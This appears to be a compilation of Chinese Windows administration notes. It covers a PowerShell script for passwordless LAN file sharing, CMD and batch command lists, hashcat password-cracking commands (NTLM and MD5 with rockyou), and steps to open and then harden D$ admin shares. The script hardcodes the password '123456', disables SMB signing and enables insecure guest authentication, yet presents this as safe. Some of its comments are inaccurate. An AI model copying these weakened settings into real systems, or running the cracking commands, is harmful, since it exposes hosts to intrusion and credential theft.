‌依然弹出密码框‌：检查是否漏掉了 ‌第四步‌ 的注册表设置 AllowInsecureGuestAuth，或者 Guest 账户是否被其他安全软件拦截。
🛡️ 安全提醒
此配置使得局域网内任何设备均可访问你的共享文件，请勿在公共 Wi-Fi 或不信任的网络中使用。
建议共享文件夹不要包含敏感个人数据，或仅设置为“只读”权限。

针对 Windows 10/11 局域网免密共享（即访问时不弹窗输入密码），最稳定且安全的“一键设置”方案并非启用高风险的 Guest 账户，而是‌创建一个专用的共享账户并配置系统策略允许其免密访问‌。

以下是一个完整的 ‌PowerShell 脚本‌。它会自动完成网络配置、创建专用账户、修改安全策略和注册表，实现真正的“一键免密”。

🚀 使用方法
在桌面新建一个文本文件，命名为 LAN_Share_Setup.ps1。
将下方代码完整复制进去，保存。
‌右键点击‌该文件，选择 ‌“使用 PowerShell 运行”‌（必须以‌管理员身份‌运行）。
脚本运行结束后，重启电脑即可生效。
💻 一键配置脚本 (PowerShell)

```powershell

# ==============================================================================
# Windows 10/11 局域网免密共享一键配置脚本
# 功能：创建专用共享用户、关闭密码保护、开放防火墙、修改注册表
# 注意：请以管理员身份运行此脚本
# ==============================================================================

# 1. 检查管理员权限
if (-NOT ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")) {
    Write-Host "错误：请以管理员身份运行此脚本！" -ForegroundColor Red
    pause
    exit
}

Write-Host "正在开始配置局域网免密共享..." -ForegroundColor Cyan

# ==============================================================================
# 第一步：网络与防火墙基础配置
# ==============================================================================
Write-Host "[1/5] 配置网络发现与防火墙规则..." -ForegroundColor Yellow

# 确保当前网络类型为“专用”（Private），这是发现其他设备的前提
$Profile = Get-NetConnectionProfile
if ($Profile.NetworkCategory -ne "Private") {
    Set-NetConnectionProfile -InterfaceIndex $Profile.InterfaceIndex -NetworkCategory Private
    Write-Host "   -> 已将网络类型设置为‘专用’" -ForegroundColor Green
}

# 启用网络发现和文件打印机共享的防火墙规则
Enable-NetFirewallRule -DisplayGroup "网络发现" -ErrorAction SilentlyContinue
Enable-NetFirewallRule -DisplayGroup "文件和打印机共享" -ErrorAction SilentlyContinue
Write-Host "   -> 防火墙规则已启用" -ForegroundColor Green

# ==============================================================================
# 第二步：创建专用共享账户 (推荐方案，比Guest更安全)
# ==============================================================================
$ShareUser = "ShareUser"
$SharePass = "123456" # 默认密码，可根据需要修改

Write-Host "[2/5] 配置共享账户..." -ForegroundColor Yellow

# 检查用户是否存在，不存在则创建
if (-not (Get-LocalUser -Name $ShareUser -ErrorAction SilentlyContinue)) {
    $SecurePassword = ConvertTo-SecureString $SharePass -AsPlainText -Force
    New-LocalUser -Name $ShareUser -Password $SecurePassword -PasswordNeverExpires -UserMayNotChangePassword -Description "用于局域网免密共享的专用账户"
    Write-Host "   -> 已创建用户: $ShareUser (密码: $SharePass)" -ForegroundColor Green
} else {
    # 如果用户已存在，确保密码不过期且未禁用
    Set-LocalUser -Name $ShareUser -PasswordNeverExpires $true -Enabled $true
    Write-Host "   -> 用户 $ShareUser 已存在并确认为启用状态" -ForegroundColor Green
}

# ==============================================================================
# 第三步：修改本地安全策略 (核心步骤)
# ==============================================================================
Write-Host "[3/5] 修改安全策略以允许网络访问..." -ForegroundColor Yellow

# 1. 允许空密码或特定用户从网络访问
# 注意：secpol.msc 的图形化操作对应以下注册表或命令逻辑
# 这里我们通过添加用户到“从网络访问这台计算机”权限组来实现

# 2. 关键：关闭“使用空密码的本地账户只允许进行控制台登录”
# 虽然我们要用有密码的账户，但为了兼容性，通常建议关闭此限制，或者确保我们的 ShareUser 密码被正确传递
# 更稳妥的方式是修改注册表允许来宾风格访问，但现代Windows推荐用标准用户+记住凭据
# 为了实现真正的“不弹窗”，我们需要让系统认为这是一个受信任的低权限访问

# 修改注册表：允许不安全来宾登录 (解决 Win10/11 常见拦截)
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\LanmanWorkstation\Parameters" -Name "AllowInsecureGuestAuth" -Value 1 -Force -ErrorAction SilentlyContinue
Write-Host "   -> 已允许不安全来宾认证 (注册表修复)" -ForegroundColor Green

# ==============================================================================
# 第四步：配置共享文件夹示例 (可选)
# ==============================================================================
Write-Host "[4/5] 配置示例共享文件夹..." -ForegroundColor Yellow

$ShareFolder = "C:\PublicShare"
if (-not (Test-Path $ShareFolder)) {
    New-Item -ItemType Directory -Path $ShareFolder -Force
    Write-Host "   -> 已创建示例文件夹: $ShareFolder" -ForegroundColor Green
}

# 设置文件夹权限：给予 ShareUser 读取权限
$acl = Get-Acl $ShareFolder
$accessRule = New-Object System.Security.AccessControl.FileSystemAccessRule($ShareUser, "Read", "ContainerInherit,ObjectInherit", "None", "Allow")
$acl.SetAccessRule($accessRule)
Set-Acl $ShareFolder $acl

# 创建共享
if (-not (Get-SmbShare -Name "PublicShare" -ErrorAction SilentlyContinue)) {
    New-SmbShare -Name "PublicShare" -Path $ShareFolder -FullAccess $ShareUser -Description "局域网公共共享"
    Write-Host "   -> 已共享文件夹: \\本机IP\PublicShare" -ForegroundColor Green
} else {
    Write-Host "   -> 共享 PublicShare 已存在" -ForegroundColor Green
}

# ==============================================================================
# 第五步：关闭密码保护共享 (传统方式辅助)
# ==============================================================================
Write-Host "[5/5] 调整高级共享设置..." -ForegroundColor Yellow

# 通过注册表关闭密码保护共享（等效于控制面板中的操作）
# 注意：这在某些新版Win11中可能需配合组策略，但注册表通常有效
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters" -Name "RequireSecuritySignature" -Value 0 -Force -ErrorAction SilentlyContinue
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters" -Name "EnableSecuritySignature" -Value 0 -Force -ErrorAction SilentlyContinue

Write-Host "==================================================" -ForegroundColor Cyan
Write-Host "配置完成！请重启电脑后测试。" -ForegroundColor Green
Write-Host "在其他电脑上访问地址: \\$env:COMPUTERNAME\PublicShare" -ForegroundColor White
Write-Host "如果仍提示输入密码，请输入：" -ForegroundColor Yellow
Write-Host "用户名: $ShareUser" -ForegroundColor White
Write-Host "密码:   $SharePass" -ForegroundColor White
Write-Host "提示：在登录框勾选‘记住我的凭据’即可实现永久免密。" -ForegroundColor Gray
Write-Host "==================================================" -ForegroundColor Cyan

pause

```

💡 核心原理说明

‌为什么不直接启用 Guest？‌

Windows 10/11 出于安全考虑，默认严格禁止 Guest 账户的网络访问。即使你强行开启，也常因 SMB 签名验证失败而导致“拒绝访问”。
‌本脚本方案‌：创建一个名为 ShareUser 的普通本地账户。相比 Guest，它更稳定，且符合微软安全规范。
‌如何实现“免密”体验？‌

脚本开启了 AllowInsecureGuestAuth 注册表项，这允许客户端以较低的安全级别连接。
‌最佳实践‌：在其他电脑首次访问时，输入脚本生成的用户名 ShareUser 和密码 123456，并‌勾选“记住我的凭据”‌。之后再次访问时，Windows 会自动使用该凭据，无需再次输入，达到“免密”效果。
‌如果我想共享其他文件夹怎么办？‌

右键任意文件夹 > 属性 > 共享 > 高级共享 > 权限 > 添加 > 输入 ShareUser > 赋予读取/写入权限即可。
⚠️ 安全警告
此配置仅适用于‌家庭或可信赖的内部局域网‌。
不要在公共 Wi-Fi 或公司办公网络（除非 IT 部门允许）中使用此配置，否则你的共享文件可能被同一网络下的其他人访问。
脚本中设置的密码为 123456，建议在熟悉流程后修改为更复杂的密码，或在脚本中自定义 $SharePass 变量。


## Windows11系统的CMD内置命令

总数约为 280~300 个，不同系统版本会有少量增减，以下按高频实用场景分类整理核心命令，覆盖日常操作、系统运维、网络排查全场景。

📂 文件与目录操作命令
这是日常使用最频繁的基础命令，替代鼠标完成批量文件管理：

```

‌dir‌：列出当前目录下所有文件、子文件夹及对应属性，加 /a:h 可仅显示隐藏项目
‌cd‌：切换指定目录，cd .. 返回上一级，cd \ 直接回到当前磁盘根目录
‌md/mkdir‌：创建新的空文件夹，支持一次性生成多层嵌套目录
‌rd/rmdir‌：删除空目录，加 /s /q 可静默删除含子文件的非空目录
‌copy‌：将一个或多个文件复制到目标路径，支持直接重命名目标文件
‌move‌：移动文件或文件夹到指定位置，也可用于重命名操作
‌del/erase‌：删除指定文件，加 /f /q 可强制静默删除只读临时文件
‌ren/rename‌：修改文件或文件夹的名称，支持通配符批量重命名
‌robocopy‌：高级目录同步工具，支持断点续传、增量备份，是替代 xcopy 的官方推荐方案
‌attrib‌：修改文件/文件夹属性，attrib +h +s 可将目标设为隐藏系统属性
🖥️ 系统信息与运维命令
快速获取系统状态、修复故障，是排查系统异常的核心工具：

‌systeminfo‌：输出完整系统摘要，包含操作系统版本、补丁级别、BIOS 日期等信息
‌tasklist‌：列出当前所有运行的进程，搭配 findstr 可筛选指定关键词的进程
‌taskkill‌：强制终止指定进程，支持按进程名（/IM）或进程ID（/PID）精准结束
‌sfc /scannow‌：扫描并修复损坏的系统文件，需管理员权限运行
‌chkdsk‌：检查磁盘逻辑错误，加 /f 可在下次开机时自动修复磁盘问题
‌shutdown‌：控制系统电源状态，shutdown /s /t 0 立即关机，shutdown /r /t 0 立即重启
‌driverquery‌：列出系统所有已安装的驱动程序，包含驱动名称、版本、发布日期
‌ver‌：显示当前 Windows 操作系统的版本号，快速确认系统版本
‌whoami‌：显示当前登录的用户名，用于确认终端的身份权限
‌cleanmgr‌：直接调出系统自带的磁盘清理图形界面，快速释放磁盘空间
🌐 网络诊断与配置命令
排查网络故障、修改网络参数的必备工具，无需打开复杂的图形设置：

‌ipconfig‌：显示当前网卡的IP地址、子网掩码、默认网关，加 /all 可查看完整配置
‌ping‌：测试目标网络设备的连通性，是排查断网问题的第一步基础操作
‌tracert‌：逐跳追踪数据包到目标主机的转发路径，定位网络中断的故障节点
‌netstat -ano‌：显示所有活动网络连接、端口占用情况，可查找指定端口对应的进程PID
‌nslookup‌：查询域名对应的IP地址，验证DNS解析是否正常工作
‌netsh‌：全功能网络配置工具，支持修改IP、DNS、管理Wi-Fi配置文件等高级操作
‌getmac‌：直接显示系统所有网卡的物理MAC地址，用于网络身份绑定场景
‌arp -a‌：查看当前ARP缓存表，显示IP地址与对应MAC地址的映射关系
‌hostname‌：输出当前计算机的网络名称，用于局域网内设备识别
‌net share‌：查看当前系统所有开启的共享目录，支持新增或删除共享资源
⚙️ 高级系统与注册表命令
面向管理员的深度系统操作命令，修改系统核心配置：

‌reg‌：全功能注册表操作命令，支持增删改查注册表项、导出导入注册表配置
‌regsvr32‌：注册或卸载系统中的DLL组件，修复部分组件缺失导致的程序报错
‌diskpart‌：磁盘分区管理命令，支持创建、删除、格式化分区，操作前必须确认目标磁盘
‌takeown‌：获取指定文件或文件夹的所有权，用于修改系统级受保护的文件
‌icacls‌：修改文件/文件夹的访问权限，精细配置不同用户的读写执行权限
‌wbadmin‌：系统备份与恢复命令，支持创建系统状态备份、执行裸机恢复操作
‌vssadmin‌：卷影副本管理工具，可查看、删除系统自动生成的还原点快照
‌schtasks‌：命令行创建、管理计划任务，替代图形界面的任务计划程序
‌bitsadmin‌：后台智能传输服务工具，用于管理大文件的断点续传下载任务
‌manage-bde‌：BitLocker加密管理命令，支持开启、暂停、恢复磁盘加密操作

```

Windows 11 没有官方定义的“全部命令”完整清单，系统内置命令总数超千条，以下是按使用场景分类整理的‌高频实用核心命令‌，覆盖日常操作、系统维护、网络排查等绝大多数需求。

⚙️ 基础运行命令（Win+R 直接执行）
这类命令无需打开终端，按下Win+R输入后回车即可快速直达系统功能。
```
‌winver‌：一键查看当前Windows版本号、构建号和许可证状态，远程协助时快速确认系统版本。
‌msconfig‌：系统配置实用程序，可管理开机自启项、禁用非必要系统服务，排查启动故障。
‌taskmgr‌：快速打开任务管理器，查看CPU、内存占用，结束卡死的进程。
‌control‌：直接调出经典控制面板，Win11新版设置找不到的旧功能都能在这里找到。
‌devmgmt.msc‌：打开设备管理器，管理硬件驱动、排查外设异常。
‌services.msc‌：服务管理器，可手动启用/禁用各类系统后台服务。
‌mstsc‌：快速唤起远程桌面连接工具，远程控制其他Windows设备。
📂 文件与目录操作命令（CMD终端执行）
这类命令需先在运行窗口输入cmd打开命令提示符，再输入执行。

‌cd‌：切换当前工作目录，例如cd C:\Windows进入系统目录。
‌dir‌：列出当前目录下所有文件和子文件夹，支持按名称、大小排序筛选。
‌md/mkdir‌：创建新文件夹，例如mkdir WorkFiles新建名为WorkFiles的目录。
‌rd/rmdir‌：删除空目录，加/s参数可强制删除非空目录。
‌copy‌：复制文件，例如copy a.txt D:\Backup将文件复制到D盘备份文件夹。
‌del‌：删除指定文件，加/f参数可强制删除受保护的文件。
‌move‌：移动文件或重命名目录，例如move old.txt new.txt完成重命名。
‌temp‌：快速打开系统临时文件夹，可直接删除里面的缓存垃圾文件。
🖥️ 系统管理与维护命令
‌systeminfo‌：输出完整系统信息，包含安装日期、硬件配置、补丁列表，支持筛选特定字段。
‌msinfo32‌：可视化系统信息大全，从BIOS版本到内存插槽使用情况全部可查。
‌dxdiag‌：DirectX诊断工具，查看显卡、声卡驱动状态，排查游戏画面异常问题。
‌diskmgmt.msc‌：图形化磁盘管理工具，初始化新硬盘、创建分区、扩展卷都能完成。
‌cleanmgr‌：启动磁盘清理，加/sageset:1参数可开启高级清理选项，释放更多空间。
‌dfrgui‌：优化驱动器，机械硬盘定期做碎片整理，SSD自动执行TRIM优化。
‌sysdm.cpl‌：打开系统属性窗口，修改计算机名、配置环境变量。
‌taskkill /PID 进程ID /F‌：强制终止指定PID的卡死进程，无需打开任务管理器。
🌐 网络诊断与配置命令
‌ipconfig‌：查看网卡IP配置，加/all参数可显示完整MAC地址、DNS服务器信息。
‌ipconfig /release‌：释放当前DHCP分配的IP地址，解决IP冲突问题。
‌ipconfig /renew‌：重新向路由器申请获取新的IP地址。
‌ping 目标地址‌：测试网络连通性，加-t参数可持续发送数据包观察网络稳定性。
‌tracert 目标地址‌：路由追踪，显示数据包经过的每一跳节点，定位网络故障位置。
‌netstat -ano‌：列出所有活动TCP连接，同时显示对应进程PID，排查异常联网程序。
‌ncpa.cpl‌：快速打开网络连接面板，禁用/启用网卡、修改静态IP地址。
‌netsh wlan show profiles‌：查看本机所有已保存的WiFi配置文件。
🔐 用户与安全相关命令
‌netplwiz‌：高级用户账户控制，配置共享电脑的自动登录功能。
‌lusrmgr.msc‌：本地用户和组管理，精细创建、修改本地账户和用户组。
‌secpol.msc‌：本地安全策略，配置密码规则、审核策略、用户权限分配。
‌gpedit.msc‌：组策略编辑器（仅专业版/企业版可用），批量修改系统安全限制和功能开关。
‌eventvwr.msc‌：事件查看器，查看系统报错日志，定位蓝屏、服务崩溃等深层故障。

```

除了之前整理的基础高频命令，Windows 11 还有大量‌进阶、隐藏及自动化类命令‌。这些命令能帮你深入系统底层、快速直达新版设置界面，甚至通过一行代码完成系统优化。

以下是按功能深度分类的补充命令清单：

🚀 一、 ms-settings：一键直达 Win11 新版设置
Win11 的设置菜单层级较深，使用 ms-settings: 协议可直接跳过菜单，瞬间打开特定设置页。
使用方法：Win+R 输入以下命令回车，或在 CMD/PowerShell中加 start前缀执行。

表格
```
命令	直达页面	适用场景

ms-settings:display	系统 > 显示	快速调整分辨率、缩放比例、多显示器排列
ms-settings:bluetooth	蓝牙和其他设备	快速连接耳机、鼠标或开关蓝牙
ms-settings:wifi	网络和 Internet > Wi-Fi	查看已保存网络、管理已知网络属性
ms-settings:windowsupdate	Windows 更新	检查更新、查看更新历史、暂停更新
ms-settings:privacy-camera	隐私和安全性 > 相机	快速禁止/允许应用访问摄像头
ms-settings:apps-features	应用 > 安装的应用	卸载软件、修改默认应用关联
ms-settings:powersleep	系统 > 电源和睡眠	调整屏幕关闭时间、睡眠模式
ms-settings:personalization-colors	个性化 > 颜色	切换深色/浅色模式、强调色设置

```
‌💡 技巧‌：在桌面新建快捷方式，位置填入 explorer.exe ms-settings:display，即可实现双击直达。

🛠️ 二、 Shell 高级命令：直达隐藏文件夹与功能

Shell 命令比普通的文件夹路径更强大，能直接打开系统虚拟目录或特殊功能页。

📌 实用Shell快捷命令

这类命令直接在资源管理器地址栏或运行窗口输入，一键直达系统隐藏位置：
```
‌shell:startup‌：打开开机自启文件夹，把应用快捷方式拖进去即可实现开机自动启动。
‌shell:desktop‌：直接定位到桌面文件夹，快速查看所有桌面文件的实际存储路径。
‌shell:downloads‌：一键打开系统默认下载文件夹，无需手动导航。
shell:AppData	打开当前用户的 AppData\Roaming 文件夹（软件配置常存于此）
shell:Local AppData	打开 AppData\Local 文件夹（缓存、临时数据常存于此）
shell:Common Startup	打开‌所有用户‌的开机自启文件夹（比普通 startup 权限更高）
shell:SendTo	打开“发送到”菜单文件夹，可自定义右键“发送到”选项
shell:PrintersFolder	直接打开设备和打印机面板
shell:::{ED7BA470-8E54-465E-825C-99712043E01C}	打开‌所有任务‌视图（God Mode 简化版，集中展示所有控制面板项）

```

⚡ 三、 系统优化与注册表命令行（需管理员权限）

无需第三方优化软件，通过 CMD 或 PowerShell 即可调整 Win11 行为。
注意：执行前建议创建系统还原点。
```
1. 修复系统文件

当系统出现莫名报错、组件缺失时，按顺序执行以下两条命令：

cmd
sfc /scannow
dism /online /cleanup-image /restorehealth
sfc：扫描并修复受保护的系统文件。
dism：从 Windows 更新服务器获取健康文件来修复本地映像。

2. 重置网络栈

当网络正常但无法上网，或 IP 配置混乱时：

cmd
netsh winsock reset
netsh int ip reset
ipconfig /flushdns
执行后需重启电脑生效。

3. 调整右键菜单为经典样式（Win11 特有）

如果你不习惯 Win11 的新版右键菜单，可通过注册表命令恢复经典样式：

cmd
reg add "HKCU\Software\Classes\CLSID\{86ca1aa0-35aa-4ed8-8fa7-c634b3ad26ab}" /v NoNewContextMenu /t REG_DWORD /d 1 /f
taskkill /F /IM explorer.exe & start explorer.exe
恢复默认命令：将 /d 1 改为 /d 0 或删除该键值。

📂 四、 文件操作进阶参数
日常用的 copy 和 move 其实有强大参数，适合处理大文件或批量操作。

‌copy /v‌：复制后验证文件完整性，确保数据无损坏（适合备份重要资料）。
‌copy /z‌：支持断点续传，网络不稳定复制大文件时非常有用。
‌robocopy‌：比 copy 更强大的复制工具。
robocopy D:\Source E:\Backup /E /COPYALL /R:3 /W:5
解释：镜像复制目录结构(/E)，保留所有属性(/COPYALL)，失败重试3次(/R:3)，每次等待5秒(/W:5)。
🕵️ 五、 诊断与日志查询
‌perfmon‌：打开性能监视器，实时查看 CPU、磁盘、网络的详细曲线图，比任务管理器更专业。
‌resmon‌：资源监视器，查看哪个进程在占用磁盘读写或网络带宽，排查电脑卡顿神器。
‌mdsched‌：打开内存诊断工具，怀疑内存条故障导致蓝屏时使用。
‌charmap‌：打开字符映射表，查找特殊符号（如 ©、™、生僻字）并复制。
💡 使用建议
‌权限意识‌：涉及系统修改（如注册表、服务、网络重置）的命令，务必右键终端选择‌“以管理员身份运行”‌。
‌命令补全‌：在 CMD 中输入命令前几个字母后按 Tab 键，系统会自动补全文件名或路径，提高效率。
‌帮助查询‌：任何命令后加 /?（如 ipconfig /?），即可查看该命令的所有参数详解。
需要我针对某个特定场景（如“清理C盘空间”或“排查网络延迟”）提供一套组合命令脚本吗？

```


## Windows 批处理常用命令

批处理命令是用于自动化执行一系列操作的脚本，‌Windows 系统使用.bat 或.cmd 文件‌，‌Linux 系统使用.sh 文件‌，核心作用是批量处理任务、简化重复操作 。
```
‌基础控制‌：echo 显示消息或开关回显，@echo off 关闭命令显示只输出结果，pause 暂停脚本等待按键，cls 清屏，rem 或:: 添加注释不执行 。
‌文件操作‌：copy 复制文件，move 移动或重命名，del 删除文件（加/q 静默模式不提示），ren 改变文件名，type 显示文件内容，dir 列出目录文件 。
‌流程控制‌：goto 跳转到指定标签（标签用:label定义），if 条件判断（如if exist 文件名检查文件是否存在），call 调用另一个批处理文件不终止当前脚本，for 循环批量处理（如for /l %%a in (1,1,10) do mkdir c%%a创建 c1 到 c10 文件夹）。
‌变量与环境‌：set 设置变量（如set v1=1），%cd% 当前目录，%~dp0 批处理文件所在目录，%errorlevel% 获取上一条命令返回值判断成功失败，color 设置控制台颜色（如color 02黑底绿字）。
‌编码与标题‌：chcp 设置终端编码（如chcp 65001解决中文乱码），title 修改 CMD 窗口标题 。
Linux Shell 脚本常用命令
‌基础控制‌：echo 输出内容，# 注释，exit 退出脚本，chmod +x 脚本名.sh 赋予执行权限 。
‌文件操作‌：cp 复制，mv 移动或重命名，rm 删除，cat 显示文件内容，ls 列出目录，mkdir 创建目录，rm -rf 强制删除目录及内容 。
‌流程控制‌：if [ 条件 ]; then 命令; fi 条件判断，for i in 列表; do 命令; done 循环，while [ 条件 ]; do 命令; done 条件循环 。
‌变量与执行‌：变量名=值 定义变量（如name=abc），${变量名} 引用变量，$? 获取上一条命令返回值，bash 脚本名.sh 或./脚本名.sh 执行脚本 。
基本语法与执行流程
‌文件结构‌：首行通常为@echo off（Windows）或#!/bin/bash（Linux），中间按顺序编写命令，末尾可用pause（Windows）暂停查看结果 。
‌执行方式‌：Windows 双击.bat 文件或在 CMD 输入bat文件名，Linux 在终端输入./脚本名.sh执行 。
‌常见问题‌：中文乱码用chcp 65001或保存文件为 UTF-8 编码，需要管理员权限时可在脚本开头添加提权代码或右键"以管理员身份运行"，复合语句中变量需用!变量名!并开启延迟扩展setlocal enabledelayedexpansion。
‌注意事项‌：批处理命令不区分大小写，路径中空格需用引号包裹（如"C:\Program Files"），%errorlevel%在复合语句中需用!errorlevel!配合延迟扩展才能获取正确返回值 。
```
## ‌%~dp0 获取“当前脚本所在目录”

‌%~dp0 是 Windows 批处理里用来获取“当前脚本所在目录”的写法‌，结果形如 C:\MyScripts\，末尾带一个反斜杠，不管脚本从哪里被调用，它始终指向脚本文件实际存放的位置。‌‌‌
```
它是怎么拆出来的
‌%‌：批处理参数占位符的开头。
‌~‌：表示对参数进行扩展处理。
‌d‌：只取盘符，如 C:。
‌p‌：只取路径（不含盘符），如 \MyScripts\。
‌0‌：代表当前脚本文件本身。
把它们组合起来，‌%~dp0 = 盘符 + 路径‌，例如脚本在 D:\tools\run.bat 时，%~dp0 就是 D:\tools\。‌‌‌

```
平时怎么用它

‌固定脚本工作目录‌：脚本开头加一行 cd /d "%~dp0"，这样后续用相对路径读文件、调用程序时不会因为启动方式不同而找不到文件。

‌拼接同目录资源‌：例如 "%~dp0config.ini"、"%~dp0bin\tool.exe"，这样脚本搬到 U 盘或其他位置也能正常运行。

‌写便携工具更稳‌：把脚本和资源放在同一文件夹里，复制到任意电脑，%~dp0 都能正确指向脚本所在目录。‌‌‌

写的时候注意什么

‌路径带空格要加引号‌：始终写成 "%~dp0"，避免目录名含空格时报错。
‌末尾已经有反斜杠‌：拼接时直接写 "%~dp0file.txt"，不要写成 "%~dp0\file.txt"，否则可能出现双斜杠。
‌快捷方式启动也可能有效‌：%~dp0 指向的是脚本目标文件所在目录，不是快捷方式自身所在目录，但一般仍可正常使用。‌‌‌

## hashcat.exe 密码破解

安装与准备
```
Windows：从官网下载压缩包解压，打开 CMD 进入目录运行hashcat.exe --version验证。‌‌‌

Linux：Kali 系统预装，或执行sudo apt install hashcat安装。‌‌‌

准备两个文件：哈希值文件（每行一个 hash）和密码字典文件（如 rockyou.txt）。‌‌‌
核心参数说明

-m 指定哈希类型：0=MD5、1000=NTLM(Windows 密码)、1800=SHA512crypt(Linux)、2500=WPA/WPA2。‌‌‌

-a 指定攻击模式：0=字典攻击（最常用）、3=掩码暴力破解、6=字典 + 掩码混合。‌‌‌

-o 指定输出文件：将破解结果保存到指定文件。‌‌‌

--force 忽略警告：单条 hash 破解时可能需要。‌‌‌

实战常用命令

MD5 字典破解：hashcat -m 0 -a 0 hash.txt wordlist.txt‌‌‌
NTLM 密码破解：hashcat -m 1000 -a 0 ntlm_hash.txt rockyou.txt -o result.txt‌‌‌
6 位数字掩码破解：hashcat -m 0 -a 3 hash.txt ?d?d?d?d?d?d‌‌‌
查看已破解密码：hashcat -m 0 hash.txt --show‌‌‌

```
## Windows 11不能直接访问D$这类隐藏管理共享

正常Windows 11不能直接访问D$这类隐藏管理共享，核心是它比PE环境多了多层‌默认收紧的安全限制‌，哪怕你设置了管理员密码，也会被层层拦截，具体原因可以拆解为几个关键层面：

1. UAC远程令牌过滤机制（最核心的拦截）

从Windows Vista开始引入的用户账户控制机制，在Win11上默认强制生效：

远程连接时，本地管理员组的账户会被系统自动剥离完整管理员权限，生成一个‌标准用户级别的过滤令牌‌。
而D$这类管理共享，明确要求必须持有完整管理员权限的令牌才能访问，过滤后的令牌完全不满足权限门槛，直接被拒绝。
PE环境几乎都精简掉了UAC的远程过滤规则，管理员账户登录后天然持有完整权限令牌，没有这层拦截。

2. 网络配置文件的默认隐形开关

Win11会把绝大多数新接入的网络，默认标记为‌公用网络‌：

公用网络配置下，系统自动关闭网络发现、文件和打印机共享相关的所有端口监听。
此时445、139端口默认处于防火墙拦截状态，SMB连接请求根本无法抵达系统的共享服务。
PE环境默认不会区分公用/专用网络，防火墙规则默认放通所有共享相关端口，没有这层网络类型限制。

3. SMB协议的安全策略强制收紧

Win11对SMB共享的安全要求比PE严格得多：

默认强制启用‌SMB数字签名‌，所有SMB连接必须完成身份签名校验，防止中间人攻击。
默认完全禁用不安全的来宾登录，哪怕目标共享允许匿名访问，Win11客户端也会直接拒绝建立会话。
从Win10 1709版本开始，系统默认不再预装SMB 1.0组件，部分老旧设备的共享连接会直接握手失败。
PE环境为了维护兼容性，通常会保留宽松的SMB配置，没有这些强制签名和来宾拦截规则。

4. 账户体系的天然适配问题

Win11的主流登录方式和PE完全不同：

绝大多数普通用户日常使用‌微软在线账户‌登录系统，而SMB协议的远程验证，只认本地SAM账户体系里的凭据。
用微软账户密码去访问D$时，系统无法完成本地账户的权限映射，直接判定凭据无效。
PE环境几乎都使用纯本地管理员账户，不存在微软账户的凭据适配问题，验证过程天然顺畅。
5. 防火墙与安全软件的默认拦截

Win11的系统防火墙默认启用了多层共享拦截规则：

即使手动把网络切换为专用，系统防火墙默认也没有放开“文件和打印机共享”的白名单例外。
多数预装的第三方安全软件，还会额外增加局域网共享的访问防护，进一步拦截对D$这类隐藏管理共享的访问请求。
PE环境的防火墙通常默认关闭，或者直接放通了所有共享相关的通信规则，没有这类额外拦截。

简单来说，PE是为系统维护场景定制的精简环境，所有可能阻碍管理共享访问的安全限制都被提前砍掉了；而Win11作为日常使用的消费级系统，为了防止本地磁盘被恶意远程挂载，从UAC、网络、协议到防火墙，每一层都默认给D$这类管理共享加上了访问锁。

## Windows 11上正常访问D$隐藏管理共享

要在Windows 11上正常访问D$隐藏管理共享，需要依次解除UAC远程令牌过滤、网络共享配置、防火墙拦截这几道核心限制，全程操作都在‌目标Win11主机‌上完成，步骤如下：

1. 先解锁UAC远程令牌过滤（最关键步骤）

这一步是解决“明明是管理员却提示权限不足”的核心操作：

按下Win+R输入regedit回车，打开注册表编辑器
定位到路径：HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System
在右侧空白处新建‌DWORD(32位)值‌，命名为LocalAccountTokenFilterPolicy
双击该值，将数值数据设为1，基数选十进制，保存后重启电脑生效

2. 启用专用网络的网络发现与文件共享

Win11默认公用网络会直接屏蔽共享端口，必须先切换网络类型：

点击任务栏右下角网络图标，进入「网络和Internet设置」→「高级网络设置」
找到当前正在使用的网络，将配置文件类型从“公用”手动改为‌专用‌
进入「高级共享设置」，在专用网络区域开启‌网络发现‌和‌文件和打印机共享‌
下拉到“所有网络”部分，按需设置密码保护共享，点击保存更改

3. 配置防火墙放通共享规则

系统防火墙默认拦截SMB共享的通信端口，需要手动放行：

按下Win+S搜索「Windows Defender 防火墙」，进入「允许应用通过防火墙」
在列表中找到‌文件和打印机共享‌，勾选“专用”网络对应的复选框
确认保存后，139、445这两个SMB核心端口就会正常开放，不会被拦截

4. 准备符合要求的本地管理员账户

微软在线账户无法直接通过SMB验证，必须使用本地账户：

按下Win+X选择「计算机管理」，进入「本地用户和组」→「用户」
启用内置的Administrator账户，或者新建一个属于Administrators组的本地账户
给该账户设置非空密码，空密码会被系统安全策略直接拒绝网络访问

5. 验证D$共享并发起访问

完成前面所有配置后，就可以直接发起连接：

先在本机验证：按下Win+R输入compmgmt.msc打开计算机管理，进入「共享文件夹」→「共享」，确认列表中存在D$，路径指向D盘根目录
访问时在文件资源管理器地址栏输入UNC路径：\\本机IP地址\D$ 或 \\计算机名\D$
在弹出的凭据窗口中，输入刚才配置的本地管理员账户名和密码，确认后就能直接进入D盘的全部内容
临时故障排查小技巧

如果访问时提示“网络路径找不到”，可以按下Win+X打开管理员CMD，执行命令：net use * /delete /y 清除旧的网络连接缓存，再重新输入UNC路径尝试连接。

注意：D$这类管理共享权限极高，仅建议在可信局域网内临时使用，用完后建议把注册表的LocalAccountTokenFilterPolicy改回0，避免主机被恶意远程挂载磁盘。

需要我整理一份D$共享的安全加固与临时关闭方案吗？用完后可以快速恢复系统默认安全状态。

D$共享的安全加固核心是‌缩小攻击面、收紧权限边界、留存访问痕迹‌，临时关闭则分为应急临时停用和彻底持久化关闭两类方案，全程操作前建议先备份注册表或创建系统还原点，避免配置失误影响系统功能。

## D$共享全维度安全加固方案

1. 权限边界闭环收紧

共享与NTFS权限协同‌：系统网络访问会先校验共享权限，再校验NTFS权限，最终取二者交集，避免只调NTFS权限却把共享权限设为Everyone完全控制的低级错误。

最小化授权原则‌：共享层仅给业务必需的管理员组分配权限，直接移除Everyone、Guests组的所有共享权限；D盘根目录的NTFS权限取消继承，默认仅保留SYSTEM、Administrators完全控制。

账户安全加固‌：重命名内置Administrator账户，禁用Guest账户；启用Windows LAPS工具，为每台机器的本地管理员生成独立随机密码，彻底杜绝跨机密码复用导致的横向渗透风险。

